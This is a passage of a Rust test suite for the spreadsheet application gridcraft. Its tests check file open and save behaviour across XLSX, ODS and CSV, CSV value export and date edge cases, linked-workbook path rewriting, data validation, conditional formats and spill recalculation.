        assert!(s.doc().unwrap().path.is_none());
        assert!(s.doc().unwrap().display_title().ends_with(".xlsx"));
        assert_eq!(v(&s, "A1"), Value::Number(42.0));
        assert_eq!(v(&s, "B1"), Value::from("Original data"));
        assert!(s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("A1").unwrap()).unwrap().formula.is_none());
        let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
        s.execute("file.open", json!({"name": "imported.xlsx", "base64": saved["base64"]})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(42.0));
    }
}

#[test]
#[cfg(not(target_arch = "wasm32"))]
fn ods_import_never_reuses_source_as_save_target() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-ods-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let bytes = ods_fixture();
    for name in ["source.ods", "disguised.xlsx"] {
        let path = dir.join(name);
        std::fs::write(&path, &bytes).unwrap();
        let mut s = s();
        s.execute("file.open", json!({"path": path})).unwrap();
        s.take_ui_requests();
        s.execute("cell.set", json!({"cell": "A1", "input": "43"})).unwrap();
        s.execute("file.save", json!({})).unwrap();
        assert!(s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Dialog(name, _) if name == "saveAs")));
        assert_eq!(std::fs::read(&path).unwrap(), bytes);
        assert!(s.execute("file.saveAs", json!({"path": dir.join("source.ods")})).is_err());
        assert!(s.execute("file.saveBytes", json!({"format": "ods"})).is_err());
        let output = dir.join("converted.xlsx");
        s.execute("file.saveAs", json!({"path": output})).unwrap();
        assert!(!s.doc().unwrap().is_dirty());
        assert_eq!(std::fs::read(&path).unwrap(), bytes);
        s.execute("file.open", json!({"name": "converted.xlsx", "base64": crate::io::base64_encode(&std::fs::read(output).unwrap())})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(43.0));
    }
    std::fs::remove_dir_all(dir).unwrap();
}

/// Open a `;` CSV by path (a double-click), edit, Save: the file keeps its `;` separator.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn saving_an_opened_semicolon_csv_keeps_semicolons() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-csv-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("cut list.csv");
    std::fs::write(&path, "1;511;184;P3_L1_led;2162PE;16;;1244121406FB\r\n1;562;510;P3_pod;2162PE;19;;124412140710\r\n").unwrap();
    let mut s = s();
    s.execute("file.open", json!({"path": path})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "600"})).unwrap();
    s.execute("file.save", json!({})).unwrap();
    assert_eq!(
        std::fs::read_to_string(&path).unwrap(),
        "1;511;184;P3_L1_led;2162PE;16;;1244121406FB\r\n1;600;510;P3_pod;2162PE;19;;124412140710\r\n"
    );
    let exported = dir.join("export.csv");
    s.execute("file.exportCsv", json!({"path": exported})).unwrap();
    assert!(std::fs::read_to_string(&exported).unwrap().starts_with("1;511;184;"));
    let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    assert!(bytes.starts_with(b"1;511;184;"));
    std::fs::remove_dir_all(dir).unwrap();
}

/// `file.exportCsv` writes displayed text by default (Excel's Save As CSV); `values: true` writes the
/// raw values for automation: full precision, ISO dates and times.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn export_csv_values_writes_raw_values_and_the_default_stays_displayed_text() {
    let mut s = s();
    for (cell, input, code) in [
        ("A1", "1234.5", "$#,##0.00"),
        ("B1", "0.123456789", "0.00"),
        ("C1", "46023", "d-mmm-yy"),
        ("D1", "46023.5", "yyyy-mm-dd hh:mm"),
        ("E1", "0.75", "h:mm"),
        ("F1", "TRUE", "General"),
        ("G1", "a,b", "General"),
        ("H1", "=1/0", "General"),
        ("I1", "1", "h:mm"),
        ("J1", "1.5", "h:mm"),
        ("K1", "46023", "yyyy-mm-dd hh:mm"),
        ("L1", "1.5", "[h]:mm"),
        ("M1", "2.5", "[>=3]yyyy-mm-dd;[<3]hh:mm"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        s.execute("home.numberFormat", json!({"range": cell, "code": code})).unwrap();
    }
    #[allow(clippy::disallowed_methods)] // native-only test: a unique temp dir name
    let nonce = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    let dir = std::env::temp_dir().join(format!("gridcraft-csv-values-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let displayed = dir.join("displayed.csv");
    s.execute("file.exportCsv", json!({"path": displayed})).unwrap();
    s.execute("file.exportCsv", json!({"path": dir.join("off.csv"), "values": false})).unwrap();
    let raw = dir.join("raw.csv");
    s.execute("file.exportCsv", json!({"path": raw, "values": true})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
    let default = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    // The default export is byte for byte what Save As CSV writes, and `values: false` is the default.
    assert_eq!(std::fs::read(&displayed).unwrap(), default);
    assert_eq!(std::fs::read(dir.join("off.csv")).unwrap(), default);
    let default = String::from_utf8(default).unwrap();
    assert!(default.starts_with("\"$1,234.50\",0.12,1-Jan-26,"), "{default}");
    assert_eq!(
        std::fs::read_to_string(&raw).unwrap(),
        "1234.5,0.123456789,2026-01-01,2026-01-01T12:00:00,18:00:00,TRUE,\"a,b\",#DIV/0!,00:00:00,12:00:00,2026-01-01T00:00:00,1.5,12:00:00\r\n"
    );
    std::fs::remove_dir_all(dir).unwrap();
}

/// Serial 60 in the 1900 date system is the fictitious 1900-02-29; `file.exportCsv {values: true}`
/// must not emit an invalid ISO 8601 calendar date (`1900-02-29` or `1900-01-00`), while keeping
/// valid neighboring dates, 1904-system dates, time-only formats, and General-formatted serials.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn export_csv_values_serial_60_avoids_invalid_iso_calendar_date() {
    let mut s = s();
    for (cell, input, code) in [
        ("A1", "59", "yyyy-mm-dd"),
        ("B1", "59.5", "yyyy-mm-dd hh:mm"),
        ("C1", "60", "yyyy-mm-dd"),
        ("D1", "60.5", "yyyy-mm-dd hh:mm"),
        ("E1", "61", "yyyy-mm-dd"),
        ("F1", "61.5", "yyyy-mm-dd hh:mm"),
        ("G1", "60.5", "h:mm"),
        ("H1", "60", "General"),
        ("I1", "0", "yyyy-mm-dd"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        s.execute("home.numberFormat", json!({"range": cell, "code": code})).unwrap();
    }
    #[allow(clippy::disallowed_methods)] // native-only test: a unique temp dir name
    let nonce = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos();
    let dir = std::env::temp_dir().join(format!("gridcraft-csv-serial60-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let raw = dir.join("raw_1900.csv");
    s.execute("file.exportCsv", json!({"path": raw, "values": true})).unwrap();
    assert_eq!(std::fs::read_to_string(&raw).unwrap(), "1900-02-28,1900-02-28T12:00:00,60,60.5,1900-03-01,1900-03-01T12:00:00,12:00:00,60,0\r\n");

    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).date_system = gridcraft_core::DateSystem::D1904;
    let raw_1904 = dir.join("raw_1904.csv");
    s.execute("file.exportCsv", json!({"path": raw_1904, "values": true})).unwrap();
    assert_eq!(
        std::fs::read_to_string(&raw_1904).unwrap(),
        "1904-02-29,1904-02-29T12:00:00,1904-03-01,1904-03-01T12:00:00,1904-03-02,1904-03-02T12:00:00,12:00:00,60,1904-01-01\r\n"
    );
    std::fs::remove_dir_all(dir).unwrap();
}

/// A workbook whose B1 is `=[1]Sheet1!A1`, linked to `link` (an external relationship target).
fn linked_workbook(link: &str) -> Vec<u8> {
    use std::io::{Cursor, Write};
    const NS_REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
    let types = r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/></Types>"#.to_string();
    let rels = format!(
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{NS_REL}/officeDocument" Target="xl/workbook.xml"/></Relationships>"#
    );
    let book = format!(
        r#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{NS_REL}"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets><externalReferences><externalReference r:id="rId2"/></externalReferences></workbook>"#
    );
    let book_rels = format!(
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{NS_REL}/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="{NS_REL}/externalLink" Target="externalLinks/externalLink1.xml"/></Relationships>"#
    );
    let sheet = r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="B1"><f>[1]Sheet1!A1</f><v>10</v></c></row></sheetData></worksheet>"#.to_string();
    let link_part = format!(
        r#"<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{NS_REL}"><externalBook r:id="rId1"><sheetNames><sheetName val="Sheet1"/></sheetNames><sheetDataSet><sheetData sheetId="0"><row r="1"><cell r="A1"><v>10</v></cell></row></sheetData></sheetDataSet></externalBook></externalLink>"#
    );
    let link_rels = format!(
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{NS_REL}/externalLinkPath" Target="{link}" TargetMode="External"/></Relationships>"#
    );
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in [
        ("[Content_Types].xml", types),
        ("_rels/.rels", rels),
        ("xl/workbook.xml", book),
        ("xl/_rels/workbook.xml.rels", book_rels),
        ("xl/worksheets/sheet1.xml", sheet),
        ("xl/externalLinks/externalLink1.xml", link_part),
        ("xl/externalLinks/_rels/externalLink1.xml.rels", link_rels),
    ] {
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        zip.write_all(data.as_bytes()).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

/// The target of the linked workbook in a saved file.
fn link_target(path: &std::path::Path) -> String {
    use std::io::Read;
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(std::fs::read(path).unwrap())).unwrap();
    let mut rels = String::new();
    zip.by_name("xl/externalLinks/_rels/externalLink1.xml.rels").unwrap().read_to_string(&mut rels).unwrap();
    let (_, after) = rels.split_once("Target=\"").unwrap();
    after.split_once('"').unwrap().0.to_string()
}

/// Save As into another folder keeps the link on the same file, as Excel does: the relative path
/// is rewritten from the new folder (#801).
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn save_as_into_another_folder_keeps_linked_workbooks_on_the_same_file() {
    let nonce = unique_nonce();
    let a = std::env::temp_dir().join(format!("gridcraft-links-{}-{nonce}", std::process::id()));
    let b = a.join("b");
    std::fs::create_dir_all(&b).unwrap();
    let dest = a.join("Dest.xlsx");
    std::fs::write(&dest, linked_workbook("Source.xlsx")).unwrap();
    let mut s = s();
    s.execute("file.open", json!({"path": dest})).unwrap();
    s.execute("file.saveAs", json!({"path": b.join("Dest.xlsx")})).unwrap();
    assert_eq!(link_target(&b.join("Dest.xlsx")), "../Source.xlsx");
    // Saved again into the folder it was read from, the path is the one it was read with.
    s.execute("file.saveAs", json!({"path": a.join("Copy.xlsx")})).unwrap();
    assert_eq!(link_target(&a.join("Copy.xlsx")), "Source.xlsx");
    // Read from a subfolder and saved into its parent, the path goes down into the subfolder.
    let deep = b.join("Deep.xlsx");
    std::fs::write(&deep, linked_workbook("Source.xlsx")).unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"path": deep})).unwrap();
    s.execute("file.saveAs", json!({"path": a.join("Deep.xlsx")})).unwrap();
    assert_eq!(link_target(&a.join("Deep.xlsx")), "b/Source.xlsx");
    std::fs::remove_dir_all(a).unwrap();
}

/// A typo like `report.cvs` must not quietly write an XLSX under that name and adopt it as the
/// document's file.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn saving_to_an_unknown_extension_is_refused() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-unknown-ext-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    for name in ["report.cvs", "report"] {
        let path = dir.join(name);
        let e = s.execute("file.save", json!({"path": path})).unwrap_err().to_string();
        assert!(e.contains(".xlsx"), "{name}: {e}");
        assert!(!path.exists(), "{name} was written");
    }
    let d = s.doc().unwrap();
    assert!(d.path.is_none());
    assert!(d.is_dirty());
    assert!(s.execute("file.saveBytes", json!({"format": "foo"})).is_err());
    s.execute("file.save", json!({"path": dir.join("report.csv")})).unwrap();
    std::fs::remove_dir_all(dir).unwrap();
}

/// An XLSX opened by its content under an unknown extension (`budget.dat`) saves back to its own
/// file as XLSX; a Save As to another unknown extension is still refused.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn an_xlsx_opened_under_an_unknown_extension_saves_back_as_xlsx() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-dat-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("budget.dat");
    let mut src = s();
    src.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    std::fs::write(&path, crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap()).unwrap();
    let mut s = s();
    s.execute("file.open", json!({"path": path})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("file.save", json!({})).unwrap();
    assert!(!s.doc().unwrap().is_dirty());
    let bytes = std::fs::read(&path).unwrap();
    assert_eq!(gridcraft_xlsx::sniff(&bytes), gridcraft_xlsx::Format::Xlsx);
    let (wb, _) = crate::io::open_bytes("book.xlsx", &bytes).unwrap();
    assert_eq!(wb.active().unwrap().value(CellRef::parse("A1").unwrap()), Value::Number(2.0));
    assert!(s.execute("file.saveAs", json!({"path": dir.join("copy.foo")})).is_err());
    assert!(!dir.join("copy.foo").exists());
    // A text file under an unknown extension opens as CSV: Save doesn't turn it into an XLSX.
    let notes = dir.join("notes.dat");
    std::fs::write(&notes, "a,b\r\n").unwrap();
    s.execute("file.open", json!({"path": notes})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "c"})).unwrap();
    assert!(s.execute("file.save", json!({})).is_err());
    assert_eq!(std::fs::read_to_string(&notes).unwrap(), "a,b\r\n");
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn validation_formulas_are_relative_and_see_the_new_value() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B1", "values": [[1], [100]]})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A2", "type": "custom", "formula1": "=A1>10"})).unwrap();
    s.execute("data.validation", json!({"range": "C1:C2", "type": "whole", "operator": "lessOrEqual", "formula1": "=B1"})).unwrap();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    assert!(ok(&mut s, "A1", "20"));
    assert!(!ok(&mut s, "A2", "5"));
    assert!(ok(&mut s, "C2", "50"));
    assert!(!ok(&mut s, "C1", "50"));
}

/// Every value of the active sheet as the incremental recalculation left it must equal a full one.
fn assert_matches_full_recalc(s: &Session) {
    let wb = &s.doc().unwrap().wb;
    let mut fresh = (**wb).clone();
    gridcraft_calc::Calc::new().recalc_all(&mut fresh);
    let (a, b) = (wb.active().unwrap(), fresh.active().unwrap());
    for row in 0..30 {
        for col in 0..12 {
            let cell = CellRef { row, col };
            assert_eq!(a.value(cell), b.value(cell), "{cell} in memory vs after a full recalc");
        }
    }
}

#[test]
fn filling_a_formula_next_to_a_spill_matches_a_full_recalc() {
    // Found by the command-sequence fuzzer: C14 spills along row 14; filling `=D14:E18` over
    // E13:F13 puts two array formulas whose areas run into that spill and into each other. The
    // incremental pass left F13 as #SPILL! while a full recalc gave F13 its array and C14
    // #SPILL!. The spill that already exists keeps its cells (as in Excel), in both.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "B18", "values": [[1], [2], [3], [4], [5], [6], [7]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C14", "input": "=TRANSPOSE(B18:B24)"})).unwrap();
    s.execute("selection.set", json!({"range": "E13"})).unwrap();
    s.execute("range.fill", json!({"range": "E13:F13", "input": "=D14:E18"})).unwrap();
    assert_eq!(v(&s, "C14"), Value::Number(1.0));
    assert_eq!(v(&s, "I14"), Value::Number(7.0));
    assert_eq!(v(&s, "F13"), Value::Error(gridcraft_core::CellError::Spill));
    assert_matches_full_recalc(&s);
}

#[test]
fn overlapping_spills_keep_the_one_that_exists_whichever_anchor_is_first() {
    use gridcraft_core::CellError::Spill;
    // E10 spills along row 10, F8 down over F10: F8 is first in reading order, E10 may be first
    // to spill. Excel keeps whichever spilled first.
    for (first, second) in [(("E10", "=SEQUENCE(1,3)"), ("F8", "=SEQUENCE(5)")), (("F8", "=SEQUENCE(5)"), ("E10", "=SEQUENCE(1,3)"))] {
        let mut s = s();
        s.execute("cell.set", json!({"cell": first.0, "input": first.1})).unwrap();
        s.execute("cell.set", json!({"cell": second.0, "input": second.1})).unwrap();
        assert_ne!(v(&s, first.0), Value::Error(Spill), "{} keeps its cells", first.0);
        assert_eq!(v(&s, second.0), Value::Error(Spill), "{} is blocked", second.0);
        assert_matches_full_recalc(&s);
        // Clearing the winner lets the other one spill.
        s.execute("edit.clearContents", json!({"range": first.0})).unwrap();
        assert_ne!(v(&s, second.0), Value::Error(Spill), "{} spills once {} is cleared", second.0, first.0);
        assert_matches_full_recalc(&s);
    }
}

#[test]
fn a_spill_growing_into_another_and_back_matches_a_full_recalc_at_every_step() {
    use gridcraft_core::CellError::Spill;
    // Both arrays already spill; F8 (first in reading order) grows down over E10's spill, is
    // #SPILL! because E10 holds those cells (as in Excel), shrinks back and spills again, then the
    // steps are undone, redone, edited inside the contested area and cleared. Every state must
    // match a full recalc.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "H1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "F8", "input": "=SEQUENCE(H1)"})).unwrap();
    s.execute("cell.set", json!({"cell": "E10", "input": "=SEQUENCE(1,3)*10"})).unwrap();
    assert_eq!(v(&s, "G10"), Value::Number(30.0));
    assert_matches_full_recalc(&s);
    let steps: [(&str, serde_json::Value); 9] = [
        ("cell.set", json!({"cell": "H1", "input": "5"})),
        ("cell.set", json!({"cell": "E10", "input": "=SEQUENCE(1,2)*10"})),
        ("cell.set", json!({"cell": "H1", "input": "1"})),
        ("edit.undo", json!({})),
        ("edit.undo", json!({})),
        ("edit.redo", json!({})),
        ("cell.set", json!({"cell": "F11", "input": "x"})),
        ("cell.set", json!({"cell": "H1", "input": "2"})),
        ("edit.clearContents", json!({"range": "E8:F10"})),
    ];
    for (i, (id, params)) in steps.iter().enumerate() {
        s.execute(id, params.clone()).unwrap();
        assert_matches_full_recalc(&s);
        if i == 0 {
            // Both held a spill: E10 holds F10, so it keeps it and F8 is blocked.
            assert_eq!(v(&s, "F8"), Value::Error(Spill));
            assert_eq!(v(&s, "F10"), Value::Number(20.0));
        }
        if i == 2 {
            assert_eq!(v(&s, "E10"), Value::Number(10.0));
            assert_eq!(v(&s, "F10"), Value::Number(20.0));
        }
        if i == 3 {
            // Undone back to the grown F8, blocked again.
            assert_eq!(v(&s, "F8"), Value::Error(Spill));
            assert_eq!(v(&s, "F10"), Value::Number(20.0));
        }
        if i == 8 {
            assert_eq!((v(&s, "F8"), v(&s, "E10"), v(&s, "F9")), (Value::Empty, Value::Empty, Value::Empty));
        }
    }
}

#[test]
fn overlapping_spills_with_no_history_go_to_the_earlier_anchor() {
    use gridcraft_core::CellError::Spill;
    // A workbook calculated for the first time (a file that carries no layout) has no entry
    // order: the anchor first in reading order wins, whatever order the formulas were set in.
    for order in [["E10", "F8"], ["F8", "E10"]] {
        let mut s = s();
        for a in order {
            let input = if a == "E10" { "=SEQUENCE(1,3)" } else { "=SEQUENCE(5)" };
            s.execute("cell.set", json!({"cell": a, "input": input})).unwrap();
        }
        let mut fresh = (*s.doc().unwrap().wb).clone();
        for i in 0..fresh.sheets.len() {
            let sh = fresh.sheet_mut(i).unwrap();
            sh.spill.clear();
            sh.spill_ranges.clear();
        }
        gridcraft_calc::Calc::new().recalc_all(&mut fresh);
        let a = fresh.active().unwrap();
        let cell = |r: &str| a.value(CellRef::parse(r).unwrap());
        assert_ne!(cell("F8"), Value::Error(Spill), "order {order:?}");
        assert_eq!(cell("E10"), Value::Error(Spill), "order {order:?}");
    }
}

#[test]
fn multi_area_rule_formulas_are_relative_to_the_top_left_cell_of_all_areas() {
    // Issue #3152: Excel writes the formula for the top-left cell of all the areas (H26), whatever
    // order they are listed in, not for the first area listed (H62).
    let mut s = s();
    s.execute("range.setValues", json!({"range": "F26:F27", "values": [[4], [5]]})).unwrap();
    s.execute("data.validation", json!({"range": "H62:H68,H26:H27,H93:H95", "type": "custom", "formula1": "=MOD($H26,$F26)=0"})).unwrap();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    assert!(ok(&mut s, "H26", "4"));
    assert!(ok(&mut s, "H26", "8"));
    assert!(!ok(&mut s, "H26", "3"));
    assert!(ok(&mut s, "H27", "10"));
    assert!(!ok(&mut s, "H27", "4"));

    // Conditional formats anchor on the same cell: `=D2>0` on D5:D6,D2:D3 checks D2 at D2.
    s.execute("range.setValues", json!({"range": "D2:D6", "values": [[1], [0], [0], [1], [0]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "D5:D6,D2:D3", "rule": {"type": "expression", "formula": "=D2>0", "preset": "greenFill"}}))
        .unwrap();
    let wb = s.doc().unwrap().wb.clone();
    let mut cache = crate::cf::CfCache::new();
    let mut styled = |c: &str| cache.look(&wb, 0, CellRef::parse(c).unwrap()).and_then(|l| l.style).is_some();
    assert_eq!([styled("D2"), styled("D3"), styled("D5"), styled("D6")], [true, false, true, false]);
}

#[test]
fn removing_a_rules_top_left_cell_rewrites_its_formulas_for_the_new_one() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    let f1 = |s: &Session| s.doc().unwrap().wb.active().unwrap().validations[0].f1.clone();

    // One area: clearing A1 off A1:A9 leaves A2:A9, whose cells still check themselves.
    s.execute("data.validation", json!({"range": "A1:A9", "type": "custom", "formula1": "=A1>10"})).unwrap();
    s.execute("data.validation", json!({"range": "A1", "clear": true})).unwrap();
    assert_eq!(f1(&s), "A2>10");
    assert!(ok(&mut s, "A2", "20"));
    assert!(!ok(&mut s, "A2", "5"));
    s.execute("data.validation", json!({"range": "A1:A9", "clear": true})).unwrap();

    // Several areas: clearing H26 moves the top-left cell to H27, where `$H27,$F27` is checked.
    s.execute("range.setValues", json!({"range": "F26:F27", "values": [[4], [5]]})).unwrap();
    s.execute("data.validation", json!({"range": "H62:H68,H26:H27", "type": "custom", "formula1": "=MOD($H26,$F26)=0"})).unwrap();
    s.execute("data.validation", json!({"range": "H26", "clear": true})).unwrap();
    assert_eq!(f1(&s), "MOD($H27,$F27)=0");
    assert!(ok(&mut s, "H27", "10"));
    assert!(!ok(&mut s, "H27", "4"));
    // Absolute and literal formulas don't move.
    s.execute("data.validation", json!({"range": "J1:J3", "type": "list", "formula1": "=$B$1:$B$2"})).unwrap();
    s.execute("data.validation", json!({"range": "J1", "clear": true})).unwrap();
    let dv = s.doc().unwrap().wb.active().unwrap().validations.iter().find(|d| d.ranges[0].a1() == "J2:J3").unwrap().f1.clone();
    assert_eq!(dv, "$B$1:$B$2");

    // Clearing the first area of each rule rebases the untouched second area.
    s.execute("range.setValues", json!({"range": "D2:D6", "values": [[1], [0], [0], [0], [1]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "D5:D6,D2:D3", "rule": {"type": "expression", "formula": "=D2>0", "preset": "greenFill"}}))
        .unwrap();
    s.execute("range.setValues", json!({"range": "E2:E6", "values": [[1], [0], [0], [0], [1]]})).unwrap();
    s.execute("range.setValues", json!({"range": "G2:G6", "values": [[0], [9], [9], [9], [0]]})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "E5:E6,E2:E3", "rule": {"type": "cellIs", "operator": "greater", "value": "=G2", "preset": "lightRedFill"}}),
    )
    .unwrap();
    s.execute("home.clearRules", json!({"range": "D2:D3,E2:E3"})).unwrap();
    let rules: Vec<gridcraft_model::CfRule> = s.doc().unwrap().wb.active().unwrap().cond_formats.iter().map(|c| c.rule.clone()).collect();
    assert!(rules.iter().any(|r| matches!(r, gridcraft_model::CfRule::Expression { formula, .. } if formula == "D5>0")), "{rules:?}");
    assert!(rules.iter().any(|r| matches!(r, gridcraft_model::CfRule::CellIs { a, .. } if a == "G5")), "{rules:?}");
    let wb = s.doc().unwrap().wb.clone();
    let mut cache = crate::cf::CfCache::new();
    let mut styled = |c: &str| cache.look(&wb, 0, CellRef::parse(c).unwrap()).and_then(|l| l.style).is_some();
    assert_eq!([styled("D5"), styled("D6"), styled("E5"), styled("E6")], [false, true, false, true]);
}

#[test]
fn clear_rules_from_selected_cells_keeps_and_reanchors_disconnected_areas() {
    use gridcraft_core::RangeRef;

    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 0], [2, 0], [3, 9], [4, 0], [5, 9], [6, 0], [7, 9], [8, 0], [9, 9], [10, 0]]}))
        .unwrap();
    s.execute("cell.set", json!({"cell": "F1", "input": "5"})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "H1:H2", "rule": {"type": "cellIs", "operator": "greaterThan", "value": 1, "preset": "redText"}}),
    )
    .unwrap();
    s.execute("home.conditionalFormat", json!({"range": "A1:A10", "rule": {"type": "expression", "formula": "=$B1>$F$1", "preset": "greenFill"}}))
        .unwrap();
    s.execute("selection.set", json!({"range": "A1:A2,A4:A6"})).unwrap();
    let before = s.doc().unwrap().wb.sheet(0).unwrap().cond_formats.clone();
    let undo_before = s.doc().unwrap().undo.len();
    s.execute("home.clearRules", json!({})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let sheet = wb.sheet(0).unwrap();
    assert_eq!(sheet.cond_formats.len(), 2);
    assert_eq!(sheet.cond_formats[1], before[1]);
    assert_eq!(sheet.value(CellRef::parse("A5").unwrap()), Value::Number(5.0));
    assert_eq!(s.doc().unwrap().undo.len(), undo_before + 1);

    let (reopened, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(wb).unwrap()).unwrap();
    for book in [wb.as_ref(), &reopened] {
        let rule = &book.sheet(0).unwrap().cond_formats[0];
        assert_eq!(rule.priority, before[0].priority);
        assert_eq!(rule.ranges, [RangeRef::parse("A3").unwrap(), RangeRef::parse("A7:A10").unwrap()]);
        assert!(matches!(&rule.rule, gridcraft_model::CfRule::Expression { formula, .. } if formula == "$B3>$F$1"));
        let mut cache = crate::cf::CfCache::new();
        let styled = ["A3", "A5", "A7", "A8", "A9", "A10"]
            .map(|cell| cache.look(book, 0, CellRef::parse(cell).unwrap()).and_then(|look| look.style).is_some());
        assert_eq!(styled, [true, false, true, false, true, false]);
    }
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().cond_formats, before);
}

#[test]
fn clear_rules_preserves_disjoint_rules_and_retains_entire_sheet_clear() {
    let mut s = s();
    for range in ["A1:A10", "C1:C10"] {
        s.execute("home.conditionalFormat", json!({"range": range, "rule": {"type": "cellIs", "operator": "greaterThan", "value": 5}})).unwrap();
    }
    let before = s.doc().unwrap().wb.sheet(0).unwrap().cond_formats.clone();
    s.execute("home.clearRules", json!({"range": "B1:B10"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().cond_formats, before);
    s.execute("home.clearRules", json!({"range": "A1:A10"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().cond_formats, [before[0].clone()]);
    s.execute("home.clearRules", json!({"sheet": true})).unwrap();
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().cond_formats.is_empty());
}

#[test]
fn samples_build() {
    for (name, _) in crate::sample::SAMPLES {
        let wb = crate::sample::build(name).unwrap_or_else(|| panic!("sample {name}"));
        assert!(!wb.sheets[0].cells.is_empty());
    }
}

/// Original minimal BIFF12 records, built in source rather than a vendor workbook fixture.
fn xlsb_fixture() -> Vec<u8> {
    use std::io::{Cursor, Write};
    fn wide(s: &str) -> Vec<u8> {
        let units: Vec<_> = s.encode_utf16().collect();
        (units.len() as u32).to_le_bytes().into_iter().chain(units.into_iter().flat_map(u16::to_le_bytes)).collect()
    }
    fn record(out: &mut Vec<u8>, id: u16, payload: &[u8]) {
        if id < 128 {
            out.push(id as u8);
        } else {
            out.extend([(id as u8 & 127) | 128, (id >> 7) as u8]);
        }
        let mut size = payload.len();
        while size >= 128 {
            out.push((size as u8 & 127) | 128);
            size >>= 7;
        }
        out.push(size as u8);
        out.extend(payload);
    }
    let mut book = vec![];
